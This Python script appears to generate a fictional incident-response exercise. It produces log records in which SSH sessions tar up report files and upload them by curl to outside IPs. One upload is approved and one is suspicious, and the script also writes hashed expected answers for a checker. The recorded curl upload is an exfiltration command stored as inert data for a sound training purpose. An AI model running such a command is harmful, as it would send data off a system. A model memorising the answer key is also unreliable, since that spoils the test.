#!/usr/bin/env python3
"""Create inert, fictional evidence. Never execute the recorded argv arrays."""
import argparse
import json
import runpy
from pathlib import Path


def fixture():
    host = 'office-relay'
    auth, processes, network = [], [], []
    for session, account, source, hour, prefix in (
        ('ssh-maint-17', 'relay_maint', '192.0.2.10', '09', 'm'),
        ('ssh-visitor-42', 'relay_guest', '192.0.2.77', '11', 's'),
    ):
        auth.append(dict(event_id=prefix+'-auth', host=host, session_id=session,
                         account=account, source_ip=source,
                         timestamp=f'2026-11-16T{hour}:00:00Z', result='accepted'))
        for index, (exe, argv) in enumerate((
            ('/usr/sbin/sshd', ['sshd', 'session']),
            ('/bin/sh', ['sh']),
            ('/usr/bin/tar', ['tar', '-cf', '/var/tmp/relay-report.tar', '/srv/relay/reports']),
            ('/usr/bin/curl', ['curl', '--upload-file', '/var/tmp/relay-report.tar',
                              'https://' + ('198.51.100.20' if prefix == 'm' else '203.0.113.88') + '/reports']),
        )):
            processes.append(dict(event_id=f'{prefix}-proc-{index}', host=host,
                                  process_guid=f'{prefix}-guid-{index}',
                                  parent_guid=(f'{prefix}-guid-0' if index == 1 else f'{prefix}-guid-1') if index else None,
                                  pid=4100+index, executable=exe, argv=argv, account=account,
                                  session_id=session, timestamp=f'2026-11-16T{hour}:0{index}:00Z'))
        network.append(dict(event_id=prefix+'-net', host=host, process_guid=prefix+'-guid-3',
                            session_id=session, destination_ip=('198.51.100.20' if prefix == 'm' else '203.0.113.88'),
                            destination_port=443, byte_count=8192,
                            timestamp=f'2026-11-16T{hour}:03:02Z'))
    maintenance = [dict(approval_id='maint-2026-17', session_id='ssh-maint-17', host=host,
                        account='relay_maint', source_ip='192.0.2.10',
                        starts_at='2026-11-16T09:00:00Z', ends_at='2026-11-16T10:00:00Z',
                        destination_ip='198.51.100.20', purpose='Approved relay report export')]
    suspicious = auth[1]
    chain = [p for p in processes if p['session_id'] == suspicious['session_id']]
    transfer = network[1]
    expected = dict(suspicious_session=suspicious['session_id'],
                    ordered_process_guids=[p['process_guid'] for p in chain],
                    destination_ip=transfer['destination_ip'], transfer_time=transfer['timestamp'],
                    evidence_event_ids=[suspicious['event_id']] + [p['event_id'] for p in chain] +
                    [transfer['event_id'], auth[0]['event_id']] +
                    [p['event_id'] for p in processes if p['session_id'] == auth[0]['session_id']] +
                    [network[0]['event_id']],
                    benign_session=auth[0]['session_id'], benign_approval_id=maintenance[0]['approval_id'])
    return dict(auth=auth, process=processes, network=network, maintenance=maintenance), expected


def generate(output):
    output = Path(output)
    output.mkdir(parents=True, exist_ok=True)
    data, expected = fixture()
    for name in ('auth', 'process', 'network'):
        (output / (name + '.jsonl')).write_text(''.join(json.dumps(row, sort_keys=True) + '\n' for row in data[name]))
    (output / 'maintenance.json').write_text(json.dumps(data['maintenance'], indent=2) + '\n')
    template = Path(__file__).resolve().parents[1] / 'player' / 'check.py'
    checker = template.read_text().splitlines()
    fingerprint = runpy.run_path(str(template))['fingerprint']
    commitments = {field: fingerprint(field, value) for field, value in expected.items()}
    checker = ["EXPECTED = " + repr(commitments) + "  # GENERATED_WORKSHEET"
               if line.startswith('EXPECTED = ') else line for line in checker]
    for name in ('README.md', 'answers.template.json'):
        content = template.with_name(name).read_bytes()
        (output / name).write_bytes(content)
    (output / 'check.py').write_text('\n'.join(checker) + '\n')
    return expected


if __name__ == '__main__':
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument('--output', type=Path, required=True)
    parser.add_argument('--solution', type=Path, help='PRIVATE expected worksheet output; never ship')
    args = parser.parse_args()
    answer = generate(args.output)
    if args.solution:
        args.solution.write_text(json.dumps(answer, indent=2) + '\n')
